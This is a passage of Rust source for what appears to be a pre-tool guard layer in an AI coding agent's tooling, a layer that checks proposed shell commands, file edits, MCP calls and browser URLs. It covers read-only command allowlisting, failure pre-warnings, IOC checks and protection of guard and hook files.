                        "D" => { idx.by_domain.insert(parts[1].to_string(), val); }
                        "C" => { idx.by_cmd.insert(parts[1].to_string(), val); }
                        _ => {}
                    }
                }
            }
            return Some(idx);
        }
    }

    let budget_ms: u64 = env::var("WM_SIM_PREWARN_BUDGET_MS")
        .ok()
        .and_then(|v| v.trim().parse::<f64>().ok())
        .map(|v| v.clamp(2.0, 14.5) as u64)
        .unwrap_or(12);
    let deadline = Instant::now() + Duration::from_millis(budget_ms);

    let mut fh = File::open(&ledger).ok()?;
    let tail_bytes = 131_072u64;
    if sz > tail_bytes {
        let _ = fh.seek(SeekFrom::Start(sz - tail_bytes));
    }
    let mut raw_bytes = Vec::new();
    fh.read_to_end(&mut raw_bytes).ok()?;
    let slice = if sz > tail_bytes {
        if let Some(pos) = raw_bytes.iter().position(|&b| b == b'\n') {
            &raw_bytes[pos + 1..]
        } else {
            &raw_bytes[..]
        }
    } else {
        &raw_bytes[..]
    };
    let text = String::from_utf8_lossy(slice);
    let mut idx = SimFailureIndex::default();
    for (i, line) in text.lines().rev().enumerate() {
        if (i & 15) == 0 && Instant::now() >= deadline {
            break;
        }
        if !line.contains("tool_failure") && !line.contains("failed") && !line.contains("reverted") {
            continue;
        }
        let row = extract_top_level_fields(
            line,
            &["event", "status", "tool", "cmd_preview", "error", "domain", "target", "observed_outcome", "rationale"],
        );
        let ev = row.get("event").map(|s| s.trim().to_ascii_lowercase()).unwrap_or_default();
        let status = row.get("status").map(|s| s.trim().to_ascii_lowercase()).unwrap_or_default();
        if ev == "tool_failure" {
            let tool_label = row.get("tool").cloned().unwrap_or_else(|| "tool".to_string());
            let preview = row.get("cmd_preview").map(|s| s.as_str()).unwrap_or("");
            let err = row.get("error").map(|s| s.as_str()).unwrap_or("");
            let mut summary: String = (if !err.is_empty() { err } else { preview })
                .split_whitespace()
                .collect::<Vec<_>>()
                .join(" ");
            if summary.is_empty() {
                summary = tool_label.clone();
            }
            let cmd_body = if let Some(idx_colon) = preview.find(':') {
                let lhs = preview[..idx_colon].trim().to_ascii_lowercase();
                let rhs = preview[idx_colon + 1..].trim();
                if lhs == tool_label.to_ascii_lowercase() { rhs } else { preview }
            } else {
                preview
            };
            let cmd_norm: String = cmd_body.split_whitespace().collect::<Vec<_>>().join(" ").chars().take(120).collect::<String>().to_ascii_lowercase();
            if cmd_norm.len() >= 4 {
                record_sim_bucket_rs(&mut idx.by_cmd, &cmd_norm, &tool_label, &summary);
            }
            for fk in extract_sim_file_keys_rs(&format!("{} {}", preview, err)) {
                record_sim_bucket_rs(&mut idx.by_file, &fk, &tool_label, &summary);
            }
        } else if matches!(status.as_str(), "failed" | "reverted") {
            let dom = row.get("domain").map(|s| s.trim().to_ascii_lowercase()).unwrap_or_default();
            let tgt = row.get("target").map(|s| s.trim().to_ascii_lowercase()).unwrap_or_default();
            let obs = row.get("observed_outcome").map(|s| s.as_str()).unwrap_or("");
            let rat = row.get("rationale").map(|s| s.as_str()).unwrap_or("");
            let mut summary: String = (if !obs.is_empty() { obs } else { rat })
                .split_whitespace()
                .collect::<Vec<_>>()
                .join(" ");
            if summary.is_empty() {
                summary = format!("sim {}", status);
            }
            if !dom.is_empty() {
                record_sim_bucket_rs(&mut idx.by_domain, &dom, "sim", &summary);
            }
            for fk in extract_sim_file_keys_rs(&tgt) {
                record_sim_bucket_rs(&mut idx.by_file, &fk, "sim", &summary);
            }
        }
    }

    let mut out = String::new();
    out.push_str(&sig_hdr);
    out.push('\n');
    let sanitize_tsv = |s: &str| s.replace(['\t', '\n', '\r'], " ");
    for (k, (c, t, s)) in &idx.by_file {
        let _ = writeln!(out, "F\t{}\t{}\t{}\t{}", sanitize_tsv(k), c, sanitize_tsv(t), sanitize_tsv(s));
    }
    for (k, (c, t, s)) in &idx.by_domain {
        let _ = writeln!(out, "D\t{}\t{}\t{}\t{}", sanitize_tsv(k), c, sanitize_tsv(t), sanitize_tsv(s));
    }
    for (k, (c, t, s)) in &idx.by_cmd {
        let _ = writeln!(out, "C\t{}\t{}\t{}\t{}", sanitize_tsv(k), c, sanitize_tsv(t), sanitize_tsv(s));
    }
    let _ = fs::create_dir_all(&sd);
    write_bytes_atomic(&cf, out.as_bytes());
    Some(idx)
}

pub(crate) fn build_sim_prewarn_rs(tool_name: &str, args: &HashMap<String, String>) -> String {
    if env::var("WM_SIM_PREWARN_OFF").ok().as_deref() == Some("1") {
        return String::new();
    }
    let mut eff_tool = tool_name.to_string();
    let mut eff_args_owned: Option<HashMap<String, String>> = None;
    if eff_tool == "call_mcp_tool" {
        let sub = args
            .get("ToolName")
            .or_else(|| args.get("toolName"))
            .or_else(|| args.get("tool_name"))
            .map(|s| s.trim().trim_matches('"'))
            .unwrap_or("");
        if sub == "apply_edits" || sub.ends_with("_apply_edits") || sub == "run_checks" || sub.ends_with("_run_checks") {
            let sub_raw = args.get("Arguments").or_else(|| args.get("arguments")).map(|s| s.trim()).unwrap_or("");
            if sub_raw.starts_with('{') {
                eff_tool = sub.to_string();
                eff_args_owned = Some(extract_top_level_fields(
                    sub_raw,
                    &["Path", "path", "TargetFile", "file_path", "target_file", "edits", "ReplacementChunks", "domain", "CommandLine", "command", "commands", "verify"],
                ));
            }
        }
    }
    let eff_args = eff_args_owned.as_ref().unwrap_or(args);
    let is_edit = matches!(
        eff_tool.as_str(),
        "edit_file" | "Edit" | "StrReplace" | "replace_file_content" | "multi_replace_file_content" | "apply_edits"
    ) || eff_tool.ends_with("_apply_edits");
    let is_cmd = matches!(eff_tool.as_str(), "run_command" | "Shell" | "Bash") || eff_tool.ends_with("_run_checks");
    if !is_edit && !is_cmd {
        return String::new();
    }
    let Some(idx) = load_sim_failure_index_rs() else {
        return String::new();
    };

    let mut match_key = String::new();
    let mut hit: Option<&(u64, String, String)> = None;

    if is_edit {
        if let Ok(paths) = collect_mutation_paths_rs(&eff_tool, eff_args) {
            for raw_p in paths {
                let norm = raw_p.replace('\\', "/").trim().trim_start_matches("./").to_ascii_lowercase();
                if norm.is_empty() {
                    continue;
                }
                let base = Path::new(&norm).file_name().and_then(|s| s.to_str()).unwrap_or("");
                for cand in [norm.as_str(), base] {
                    if !cand.is_empty() {
                        if let Some(v) = idx.by_file.get(cand) {
                            match_key = cand.to_string();
                            hit = Some(v);
                            break;
                        }
                    }
                }
                if hit.is_some() { break; }
                let dom_arg = eff_args.get("domain").map(|s| s.trim().to_ascii_lowercase()).unwrap_or_default();
                if !dom_arg.is_empty() {
                    if let Some(v) = idx.by_domain.get(&dom_arg) {
                        match_key = dom_arg;
                        hit = Some(v);
                        break;
                    }
                }
                let segs: Vec<&str> = norm.split('/').collect();
                for seg in segs.iter().take(segs.len().saturating_sub(1)) {
                    if seg.len() >= 3 {
                        if let Some(v) = idx.by_domain.get(*seg) {
                            match_key = (*seg).to_string();
                            hit = Some(v);
                            break;
                        }
                    }
                }
                if hit.is_some() { break; }
            }
        }
    }

    if hit.is_none() && is_cmd {
        let mut cmds: Vec<String> = Vec::new();
        for k in ["CommandLine", "command", "verify"] {
            if let Some(v) = eff_args.get(k).filter(|s| !s.is_empty()) {
                cmds.push(v.clone());
            }
        }
        if let Some(raw_cmds) = eff_args.get("commands") {
            for el in extract_json_array_elements(raw_cmds, 32) {
                if el.trim_start().starts_with('{') {
                    if let Some(c) = extract_top_level_fields(&el, &["command"]).get("command") {
                        if !c.is_empty() { cmds.push(c.clone()); }
                    }
                } else if !el.is_empty() {
                    cmds.push(el);
                }
            }
        }
        for cmd in cmds {
            let cmd_norm: String = cmd.split_whitespace().collect::<Vec<_>>().join(" ").chars().take(120).collect::<String>().to_ascii_lowercase();
            if let Some(v) = idx.by_cmd.get(&cmd_norm) {
                match_key = cmd_norm.chars().take(64).collect();
                hit = Some(v);
                break;
            }
            if cmd_norm.len() >= 12 {
                for (k, v) in &idx.by_cmd {
                    if k.len() >= 12 && (cmd_norm.starts_with(k.as_str()) || k.starts_with(cmd_norm.as_str())) {
                        match_key = k.chars().take(64).collect();
                        hit = Some(v);
                        break;
                    }
                }
                if hit.is_some() { break; }
            }
            for fk in extract_sim_file_keys_rs(&cmd) {
                if let Some(v) = idx.by_file.get(&fk) {
                    match_key = fk;
                    hit = Some(v);
                    break;
                }
            }
            if hit.is_some() { break; }
            let dom_arg = eff_args.get("domain").map(|s| s.trim().to_ascii_lowercase()).unwrap_or_default();
            if !dom_arg.is_empty() {
                if let Some(v) = idx.by_domain.get(&dom_arg) {
                    match_key = dom_arg;
                    hit = Some(v);
                    break;
                }
            }
            for tok in cmd_norm.replace(['/', '='], " ").split_whitespace() {
                let t = tok.trim_matches(|c: char| matches!(c, '"' | '\'' | '`' | '.' | ',' | ':' | ';' | '(' | ')'));
                if t.len() >= 4 {
                    if let Some(v) = idx.by_domain.get(t) {
                        match_key = t.to_string();
                        hit = Some(v);
                        break;
                    }
                }
            }
            if hit.is_some() { break; }
        }
    }

    let Some((cnt, src, summary)) = hit else {
        return String::new();
    };
    let summary_clean: String = summary.split_whitespace().collect::<Vec<_>>().join(" ").chars().take(110).collect();
    format!("[SIM L2 Pre-Warn] {}x recent failure on `{}` ({}): {}", cnt, match_key, src, summary_clean)
}

// --- Safe Pipe / Compound Read-Only Fast-Path in Rust (eliminates 300ms Py cold-start) ---

fn split_unquoted_pipeline_or_seq(s: &str) -> Option<Vec<String>> {
    let bytes = s.as_bytes();
    let n = bytes.len();
    let mut parts = Vec::new();
    let mut cur = String::new();
    let mut in_s = false;
    let mut in_d = false;
    let mut esc = false;
    let mut i = 0usize;
    while i < n {
        let ch = bytes[i];
        if esc {
            if let Some(c) = s[i..].chars().next() { cur.push(c); esc = false; i += c.len_utf8(); } else { break; }
            continue;
        }
        if in_s {
            if ch == b'\'' { in_s = false; }
            if let Some(c) = s[i..].chars().next() { cur.push(c); i += c.len_utf8(); } else { break; }
            continue;
        }
        if in_d {
            if ch == b'\\' { esc = true; cur.push('\\'); i += 1; continue; }
            if ch == b'"' { in_d = false; }
            if let Some(c) = s[i..].chars().next() { cur.push(c); i += c.len_utf8(); } else { break; }
            continue;
        }
        match ch {
            b'\\' => { esc = true; cur.push('\\'); i += 1; continue; }
            b'\'' => { in_s = true; cur.push('\''); i += 1; continue; }
            b'"' => { in_d = true; cur.push('"'); i += 1; continue; }
            b'$' | b'`' | b'(' | b')' | b'<' => return None,
            b'>' => {
                // Allow only `2>&1`, `2>/dev/null`, `>/dev/null`
                let rem = &s[i..];
                if rem.starts_with(">/dev/null") {
                    cur.push_str(">/dev/null");
                    i += ">/dev/null".len();
                    continue;
                }
                if rem.starts_with(">&1") || rem.starts_with(">&2") {
                    cur.push_str(&rem[..3]);
                    i += 3;
                    continue;
                }
                return None;
            }
            b'|' => {
                if i + 1 < n && bytes[i + 1] == b'|' {
                    parts.push(std::mem::take(&mut cur));
                    i += 2;
                    continue;
                }
                parts.push(std::mem::take(&mut cur));
                i += 1;
                continue;
            }
            b'&' => {
                if i + 1 < n && bytes[i + 1] == b'&' {
                    parts.push(std::mem::take(&mut cur));
                    i += 2;
                    continue;
                }
                return None;
            }
            b';' | b'\n' => {
                parts.push(std::mem::take(&mut cur));
                i += 1;
                continue;
            }
            _ => {}
        }
        if let Some(c) = s[i..].chars().next() { cur.push(c); i += c.len_utf8(); } else { break; }
    }
    if esc || in_s || in_d {
        return None;
    }
    parts.push(cur);
    Some(parts)
}

fn is_compound_segment_safe_rs(seg: &str) -> bool {
    let trimmed = seg.trim();
    if trimmed.is_empty() || trimmed.starts_with('#') {
        return true;
    }
    let cleaned = trimmed
        .replace("2>&1", " ")
        .replace("2>/dev/null", " ")
        .replace(">/dev/null", " ");
    let Some(mut toks) = posix_shlex_split(cleaned.trim()) else {
        return false;
    };
    while !toks.is_empty() && toks[0].contains('=') && !toks[0].starts_with('-') {
        toks.remove(0);
    }
    if toks.is_empty() {
        return true;
    }
    let base = Path::new(&toks[0]).file_name().and_then(|s| s.to_str()).unwrap_or(&toks[0]);
    if !COMPOUND_SAFE_CMDS.contains(&base) {
        return false;
    }
    let args = &toks[1..];
    match base {
        "sed" => !args.iter().any(|a| a == "-i" || a.starts_with("-i") || a == "--in-place" || a.starts_with("--in-place")),
        "find" => !args.iter().any(|a| matches!(a.as_str(), "-exec" | "-execdir" | "-ok" | "-okdir" | "-delete" | "-fls" | "-fprint" | "-fprint0" | "-fprintf")),
        "rg" => !args.iter().any(|a| a == "--pre" || a.starts_with("--pre=")),
        "git" => is_pretool_safe_squeezable("git", args),
        "cargo" => is_pretool_safe_squeezable("cargo", args),
        "go" => is_pretool_safe_squeezable("go", args),
        "npm" | "pnpm" | "yarn" => is_pretool_safe_squeezable(base, args),
        "python" | "python3" => {
            if let Some(first_nonflag) = args.iter().find(|a| !a.starts_with('-')) {
                is_safe_py_test_or_bench_rs(first_nonflag) || (args.len() >= 2 && args[0] == "-m" && matches!(args[1].as_str(), "pytest" | "unittest" | "mypy" | "ruff"))
            } else {
                false
            }
        }
        "xargs" => false,
        _ => true,
    }
}

pub(crate) fn maybe_wrap_safe_compound_rs(cmd_line: &str) -> Option<String> {
    if env::var("WM_SQUEEZE_OFF").ok().as_deref() == Some("1") {
        return None;
    }
    let s = cmd_line.trim();
    if s.is_empty() || s.contains("wm-squeeze") {
        return None;
    }
    let sq = env::var("WM_SQUEEZE_BIN")
        .ok()
        .filter(|x| !x.is_empty())
        .or_else(|| {
            if env::var("PATH")
                .ok()
                .map(|p| p.split(':').any(|d| Path::new(d).join("wm-squeeze").is_file()))
                .unwrap_or(false)
            {
                Some("wm-squeeze".to_string())
            } else {
                find_wm_squeeze_rs()
            }
        })
        .unwrap_or_else(|| "wm-squeeze".to_string());

    // Inline python3 heredoc: [cd X && ] python3 [-u|-B|-S] - <<'PY'
    if s.contains('\n') && env::var("WM_SQUEEZE_HEREDOC_OFF").ok().as_deref() != Some("1") {
        let lines: Vec<&str> = s.lines().collect();
        if lines.len() >= 2 {
            let first = lines[0].trim();
            if first.contains("<<") && !first.contains('|') && !first.contains(';') && !first.contains('$') && !first.contains('`') {
                if let Some((before_hd, hd_rest)) = first.split_once("<<") {
                    let tag = hd_rest
                        .split_whitespace()
                        .next()
                        .unwrap_or("")
                        .trim_matches('\'')
                        .trim_matches('"');
                    let last_ne = lines[1..].iter().rev().find(|l| !l.trim().is_empty()).map(|l| l.trim()).unwrap_or("");
                    if !tag.is_empty() && last_ne == tag {
                        let bh = before_hd.trim();
                        if bh.ends_with("python3 -") || bh.ends_with("python -") || bh.contains("python3 -") {
                            let clean_first = strip_trailing_redirs_rs(first);
                            let cmd_lbl = crate::normalize_cmd_head(clean_first);
                            let mut out = format!("set -o pipefail; {} 2>&1 | {} --pipe --kind generic --cmd {}", clean_first, shell_quote(&sq), shell_quote(&cmd_lbl));
                            for ln in &lines[1..] {
                                out.push('\n');
                                out.push_str(ln);
                            }
                            return Some(out);
                        }
                    }
                }
            }
        }
    }

    let segs = split_unquoted_pipeline_or_seq(s);
    if let Some(segs) = segs {
        if !segs.is_empty() && segs.iter().all(|seg| is_compound_segment_safe_rs(seg)) {
            let cmd_lbl = crate::normalize_cmd_head(s);
            return Some(format!(
                "set -o pipefail; (set +o pipefail\n{}\n) 2>&1 | {} --pipe --kind generic --cmd {}",
                s,
                shell_quote(&sq),
                shell_quote(&cmd_lbl)
            ));
        }
    }
    maybe_wrap_safe_readonly_for_loop_rs(s, &sq)
}

fn maybe_wrap_safe_readonly_for_loop_rs(s: &str, sq: &str) -> Option<String> {
    if env::var("WM_SQUEEZE_COMPOUND_OFF").ok().as_deref() == Some("1") {
        return None;
    }
    let cleaned = strip_trailing_redirs_rs(s).trim();
    if cleaned.is_empty() {
        return None;
    }
    // Match `^for\s+[A-Za-z_][A-Za-z0-9_]*\s+in\b`
    let after_for = cleaned.strip_prefix("for")?;
    if !after_for.starts_with(char::is_whitespace) {
        return None;
    }
    let after_ws1 = after_for.trim_start();
    let var_len = after_ws1
        .bytes()
        .take_while(|b| b.is_ascii_alphanumeric() || *b == b'_')
        .count();
    if var_len == 0 {
        return None;
    }
    let first_b = after_ws1.as_bytes()[0];
    if !(first_b.is_ascii_alphabetic() || first_b == b'_') {
        return None;
    }
    let after_var = &after_ws1[var_len..];
    if !after_var.starts_with(char::is_whitespace) {
        return None;
    }
    let after_ws2 = after_var.trim_start();
    let after_in = after_ws2.strip_prefix("in")?;
    if !after_in.is_empty() && after_in.as_bytes()[0].is_ascii_alphanumeric() || after_in.starts_with('_') {
        return None;
    }

    // Match `(?:^|[;\n])\s*done\s*$`
    let trimmed_end = cleaned.trim_end();
    let before_done = trimmed_end.strip_suffix("done")?;
    let prefix = before_done.trim_end_matches(|c: char| c == ' ' || c == '\t');
    if !prefix.is_empty() && !prefix.ends_with(';') && !prefix.ends_with('\n') {
        return None;
    }
    let prefix = if prefix.ends_with(';') || prefix.ends_with('\n') {
        &prefix[..prefix.len() - 1]
    } else {
        prefix
    };

    let hdr_end = cleaned.len() - after_in.len();
    if hdr_end > prefix.len() {
        return None;
    }

    let pbytes = prefix.as_bytes();
    let np = pbytes.len();
    let mut in_s = false;
    let mut in_d = false;
    let mut esc = false;
    let mut i = hdr_end;
    let mut body: Option<&str> = None;

    while i < np {
        let ch = pbytes[i];
        if esc {
            esc = false;
            i += 1;
            continue;
        }
        if in_s {
            if ch == b'\'' {
                in_s = false;
            }
            i += 1;
            continue;
        }
        if in_d {
            if ch == b'\\' {
                esc = true;
            } else if ch == b'"' {
                in_d = false;
            } else if ch == b'`' || (ch == b'$' && i + 1 < np && pbytes[i + 1] == b'(') {
                return None;
            }
            i += 1;
            continue;
        }
        match ch {
            b'\\' => {
                esc = true;
                i += 1;
                continue;
            }
            b'\'' => {
                in_s = true;
                i += 1;
                continue;
            }
            b'"' => {
                in_d = true;
                i += 1;
                continue;
            }
            b'`' | b'(' | b')' | b'{' | b'}' | b'<' | b'>' => return None,
            b'$' if i + 1 < np && pbytes[i + 1] == b'(' => return None,
            b';' | b'\n' => {
                let rem = prefix[i..].trim_start_matches(|c: char| c == ';' || c == '\n' || c.is_whitespace());
                if let Some(after_do) = rem.strip_prefix("do") {
                    if after_do.is_empty()
                        || (!after_do.as_bytes()[0].is_ascii_alphanumeric() && !after_do.starts_with('_'))
                    {
                        body = Some(after_do.trim());
                        break;
                    }
                }
            }
            _ => {}
        }
        i += 1;
    }

    if in_s || in_d || esc {
        return None;
    }
    let body = body.filter(|b| !b.is_empty())?;
    let segs = split_unquoted_pipeline_or_seq(body)?;
    if segs.is_empty() || !segs.iter().all(|seg| is_compound_segment_safe_rs(seg)) {
        return None;
    }

    let cmd_lbl = crate::normalize_cmd_head(cleaned);
    Some(format!(
        "set -o pipefail; (set +o pipefail\n{}\n) 2>&1 | {} --pipe --kind generic --cmd {}",
        s,
        shell_quote(sq),
        shell_quote(&cmd_lbl)
    ))
}

// --- Native Fast Handlers for call_mcp_tool, fast_run_checks, fast_apply_edits, webview_browser, update_steps ---

pub(crate) fn build_rollover_nudge_rs(conv_id: &str, cur_ctx: u64, regime: &str, cwd: &str) -> String {
    if !matches!(regime, "conserving" | "stressed" | "critical") {
        return String::new();
    }
    let san = if conv_id.is_empty() { "session".to_string() } else { pretool_san_id(conv_id) };
    let cid8: String = san.chars().take(8).collect();
    let track = detect_latest_waterfall_track();
    let cmd = build_self_rollover_cmd(&cid8, &track, cwd);
    let k = cur_ctx / 1000;
    let tag = if regime.is_empty() { "pressure" } else { regime };
    format!(
        "[Lakshmi Rollover Nudge | {} {}k] Run `wm-waterfall pour` + `{}` at next clean boundary.",
        tag, k, cmd
    )
}

fn is_truthy_ro_val(s: &str) -> bool {
    matches!(s.trim().to_ascii_lowercase().as_str(), "1" | "true" | "yes" | "on")
}

fn json_has_truthy_key_rs(cfg: &str, key: &str) -> bool {
    let needle = format!("\"{}\"", key);
    let mut search_from = 0usize;
    while let Some(pos) = cfg[search_from..].find(&needle) {
        let after_key = search_from + pos + needle.len();
        let rest = cfg[after_key..].trim_start();
        if let Some(after_colon) = rest.strip_prefix(':') {
            let val_part = after_colon.trim_start();
            if let Some(quoted) = val_part.strip_prefix('"') {
                if let Some(end_q) = quoted.find('"') {
                    if is_truthy_ro_val(&quoted[..end_q]) {
                        return true;
                    }
                }
            } else if val_part.len() >= 4 && val_part[..4].eq_ignore_ascii_case("true") {
                return true;
            }
        }
        search_from = after_key;
    }
    let low = cfg.to_ascii_lowercase();
    low.contains("wm_read_only=1") || low.contains("wm_read_only=true")
}

fn is_whitemagic_mcp_readonly_rs() -> bool {
    if let Ok(v) = env::var("WM_READ_ONLY") {
        if is_truthy_ro_val(&v) {
            return true;
        }
    }
    let cfg_p = env::var("WM_MCP_CONFIG_PATH")
        .ok()
        .filter(|s| !s.is_empty())
        .unwrap_or_else(|| format!("{}/.gemini/config/mcp_config.json", env::var("HOME").unwrap_or_default()));
    if let Ok(cfg) = fs::read_to_string(cfg_p) {
        if cfg.contains("--read-only") || cfg.contains("--readonly") || json_has_truthy_key_rs(&cfg, "WM_READ_ONLY") {
            return true;
        }
    }
    false
}

pub(crate) fn handle_call_mcp_tool_rs(
    args: &HashMap<String, String>,
    all_arg_keys: &[String],
    payload: &HashMap<String, String>,
    cmds: &[String],
    payload_cwd: &str,
    fallback_py: Option<&str>,
    stdin_buf: &str,
) {
    let server = args.get("ServerName").or_else(|| args.get("serverName")).map(|s| s.trim()).unwrap_or("");
    let mtool = args.get("ToolName").or_else(|| args.get("toolName")).map(|s| s.trim()).unwrap_or("");
    if server.is_empty() || mtool.is_empty() {
        pretool_decision(
            "deny",
            "[MCP Precondition Guard] Missing or empty `ServerName`/`ToolName` on `call_mcp_tool`. Pass non-empty strings for `ServerName`, `ToolName`, and a JSON object (or JSON-object string) for `Arguments`.",
        );
        return;
    }
    let raw_args = args.get("Arguments").or_else(|| args.get("arguments"));
    let Some(rarg) = raw_args else {
        pretool_decision(
            "deny",
            &format!("[MCP Precondition Guard] Missing `Arguments` for `call_mcp_tool({}/{})`. Pass `Arguments: {{}}` (or `'{{}}'`).", server, mtool),
        );
        return;
    };
    let s_arg = rarg.trim();
    if s_arg.is_empty() || s_arg == "null" {
        pretool_decision(
            "deny",
            &format!("[MCP Precondition Guard] Empty/null `Arguments` for `call_mcp_tool({}/{})`. Pass `{{}}` or a valid JSON object.", server, mtool),
        );
        return;
    }
    if !s_arg.starts_with('{') {
        pretool_decision(
            "deny",
            &format!("[MCP Precondition Guard] Malformed `Arguments` for `call_mcp_tool({}/{})`: expected a JSON object (`{{...}}`).", server, mtool),
        );
        return;
    }
    let srv_low = server.to_ascii_lowercase();
    let tool_low = mtool.to_ascii_lowercase();
    if srv_low == "colab" || srv_low.starts_with("colab_") || srv_low.starts_with("colab-") {
        run_py_fallback(fallback_py, stdin_buf);
        return;
    }
    if (srv_low == "cua" || tool_low == "cua_dispatch") && s_arg.to_ascii_lowercase().contains("timeout") {
        run_py_fallback(fallback_py, stdin_buf);
        return;
    }
    if srv_low == "whitemagic"
        && matches!(tool_low.as_str(), "session_checkpoint" | "memory_remember" | "session_record" | "galaxy_fork" | "mesh_sync")
        && env::var("WM_ALLOW_RO_MCP_MUTATION").ok().as_deref() != Some("1")
        && is_whitemagic_mcp_readonly_rs()
    {
        pretool_decision(
            "deny",
            &format!("[MCP Precondition Guard] Blocked `call_mcp_tool({}/{})`: local `whitemagic` MCP server runs in read-only mode (mutations refused). Use `wm3` CLI instead.", server, mtool),
        );
        return;
    }
    if let Some((dec, reason)) = check_edict_lease_guard_rs("call_mcp_tool", args, payload_cwd) {
        pretool_decision(dec, &reason);
        return;
    }
    if let Some(ioc_hit) = check_citadel_ioc_rs(s_arg) {
        append_kekkai_receipt_rs("call_mcp_tool", "FORCE_ASK", true, &format!("citadel_ioc_match:{}", ioc_hit), s_arg, Some(&ioc_hit), 0.1);
        pretool_decision("force_ask", &format!("[Citadel IOC Guard] Matched synced IOC signature `{}` in MCP payload. Confirm explicitly before proceeding.", ioc_hit));
        return;
    }
    record_xp_shadow_rs("call_mcp_tool", args, all_arg_keys, payload, cmds);
    let sim_w = build_sim_prewarn_rs("call_mcp_tool", args);
    if !sim_w.is_empty() {
        let prev = current_pretool_advisory();
        let merged = if prev.is_empty() { sim_w } else { format!("{}\n{}", prev, sim_w) };
        set_pretool_advisory(&merged);
    }
    pretool_allow();
}

pub(crate) fn handle_webview_browser_rs(
    args: &HashMap<String, String>,
    all_arg_keys: &[String],
    payload: &HashMap<String, String>,
    cmds: &[String],
    cur_ctx: u64,
    regime: &str,
) {
    let url = args.get("Url").or_else(|| args.get("url")).map(|s| s.as_str()).unwrap_or("");
    if let Some(ioc_hit) = check_citadel_ioc_rs(url) {
        append_kekkai_receipt_rs("webview_browser", "FORCE_ASK", true, &format!("citadel_ioc_match:{}", ioc_hit), url, Some(&ioc_hit), 0.1);
        pretool_decision("force_ask", &format!("[Citadel IOC Guard] Matched synced IOC signature `{}` in URL. Confirm explicitly before proceeding.", ioc_hit));
        return;
    }
    record_xp_shadow_rs("webview_browser", args, all_arg_keys, payload, cmds);
    if env::var("WM_BROWSER_EFFICIENCY_OFF").ok().as_deref() != Some("1")
        && (cur_ctx >= 100_000 || matches!(regime, "stressed" | "critical"))
    {
        if env::var("WM_ALLOW_HEAVY_WEBVIEW").ok().as_deref() != Some("1") {
            let reason = format!(
                "[Lakshmi Browser Guard] Session is {} ({}k ctx). Prefer `firecrawl_scrape` / `cua_dispatch` or confirm `webview_browser` explicitly (WM_ALLOW_HEAVY_WEBVIEW=1).",
                if regime.is_empty() { "high-ctx" } else { regime },
                cur_ctx / 1000
            );
            pretool_decision("force_ask", &reason);
            return;
        }
    }
    pretool_allow();
}

pub(crate) fn handle_update_steps_rs(conv_id: &str) {
    if env::var("WM_SOLO_UPDATE_STEPS_OFF").ok().as_deref() == Some("1") || conv_id.is_empty() {
        pretool_allow();
        return;
    }
    let san = pretool_san_id(conv_id);
    let sd = pretool_state_dir();
    let sf = sd.join(format!("solo_steps_{}.json", san));
    if let Ok(txt) = fs::read_to_string(&sf) {
        let f = extract_top_level_fields(&txt, &["count"]);
        let cnt = f.get("count").and_then(|s| s.parse::<u64>().ok()).unwrap_or(0) + 1;
        write_bytes_atomic(&sf, format!("{{\"count\":{}}}", cnt).as_bytes());
    } else {
        let _ = fs::create_dir_all(&sd);
        write_bytes_atomic(&sf, b"{\"count\":1}");
    }
    pretool_allow();
}

// --- Zero-Spawn XP Shadow Observation Fast-Path (<0.5ms, zero SQLite) ---

const XP_CONTROL_PLANE_TOOLS: &[&str] = &[
    "swarm",
    "invoke_subagent",
    "send_message",
    "post_message",
    "schedule",
    "manage_task",
    "manage_subagents",
    "update_focus",
    "update_steps",
    "ask_question",
];

const XP_MUTATING_TOOLS: &[&str] = &[
    "write_file",
    "edit_file",
    "write_to_file",
    "replace_file_content",
    "multi_replace_file_content",
    "Write",
    "Edit",
    "StrReplace",
    "mcp_whitemagic-agy-kit_fast_apply_edits",
    "mcp_agy-fast_fast_apply_edits",
];

const XP_NETWORK_TOOLS: &[&str] = &[
    "search_web",
    "webview_browser",
    "mcp_firecrawl_firecrawl_scrape",
    "mcp_firecrawl_firecrawl_map",
    "mcp_firecrawl_firecrawl_crawl",
];

const XP_FILE_EXT_TOOLS: &[&str] = &[
    "edit_file",
    "write_file",
    "read_file",
    "replace_file_content",
    "multi_replace_file_content",
    "write_to_file",
    "Read",
    "Write",
    "Edit",
    "StrReplace",
];

const XP_READONLY_GUARD_TOOLS: &[&str] = &[
    "read_file",
    "read_slices",
    "mcp_whitemagic-agy-kit_fast_read_slices",
    "Read",
    "view_file",
];

fn is_guard_ident_byte(b: u8) -> bool {
    b.is_ascii_alphanumeric() || b == b'_'
}

fn find_word_boundary_match(hay: &[u8], needle: &[u8], from: usize) -> Option<usize> {
    if needle.is_empty() || hay.len() < needle.len() || from >= hay.len() {
        return None;
    }
    let last = hay.len() - needle.len();
    let mut i = from;
    while i <= last {
        if &hay[i..i + needle.len()] == needle {
            let left_ok = i == 0 || !is_guard_ident_byte(hay[i - 1]);
            if left_ok {
                return Some(i);
            }
        }
        i += 1;
    }
    None
}

/// Parity port of Python `lane_promoter._GUARD_FILE_RX` (case-insensitive, zero regex deps).
pub(crate) fn matches_guard_file_rs(raw: &str) -> bool {
    if raw.is_empty() {
        return false;
    }
    let low = raw.to_ascii_lowercase();
    let bytes = low.as_bytes();
    if low.contains(".git/hooks/") || low.contains("landlock") || low.contains("seccomp") {
        return true;
    }
    for name in [
        b"pre_tool_guard.py".as_slice(),
        b"lane_promoter.py".as_slice(),
        b"post_tool_sim.py".as_slice(),
        b"autonomy_v3.py".as_slice(),
        b"hooks.json".as_slice(),
    ] {
        if find_word_boundary_match(bytes, name, 0).is_some() {
            return true;
        }
    }
    let wm_cli = b"wm-lane-promoter";
    let mut pos = 0usize;
    while let Some(idx) = find_word_boundary_match(bytes, wm_cli, pos) {
        let end = idx + wm_cli.len();
        if end == bytes.len()
            || bytes[end].is_ascii_whitespace()
            || matches!(bytes[end], b'\'' | b'"' | b'`' | b';' | b'|' | b'&' | b'/')
        {
            return true;
        }
        pos = idx + 1;
    }
    let mut s_pos = 0usize;
    while let Some(idx) = low[s_pos..].find("systemd/") {
        let after = s_pos + idx + "systemd/".len();
        if low[after..].contains(".service") {
            return true;
        }
        s_pos = after;
    }
    false
}

/// Like `extract_target_paths_rs`, plus `files`/`slices`/`requests` for `read_slices`
/// without altering `canonical_skeleton_rs` or `pattern_hash`.
fn extract_security_paths_rs(
    args: &HashMap<String, String>,
    payload: &HashMap<String, String>,
    cmds: &[String],
) -> Vec<String> {
    let mut paths = extract_target_paths_rs(args, payload, cmds);
    for list_key in ["files", "slices", "requests"] {
        if let Some(raw) = args.get(list_key) {
            let t = raw.trim();
            if t.starts_with('[') {
